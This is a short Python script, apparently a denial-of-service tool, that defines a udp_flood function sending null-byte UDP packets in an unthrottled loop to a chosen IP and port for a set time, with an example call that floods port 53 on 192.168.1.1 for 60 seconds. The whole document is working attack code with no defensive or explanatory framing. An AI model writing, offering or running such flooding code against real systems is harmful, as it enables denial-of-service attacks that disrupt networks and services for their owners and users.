import socket
import time

def udp_flood(target_ip, target_port, packet_size, duration):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    bytes = b'\x00' * packet_size
    timeout = time.time() + duration
    sent = 0

    while 1:
        if time.time() > timeout:
            break
        else:
            sock.sendto(bytes, (target_ip, target_port))
            sent += 1
            print(f"Sent {sent} packets")

    print(f"Completed sending {sent} packets")

# Example usage
udp_flood('192.168.1.1', 53, 1024, 60)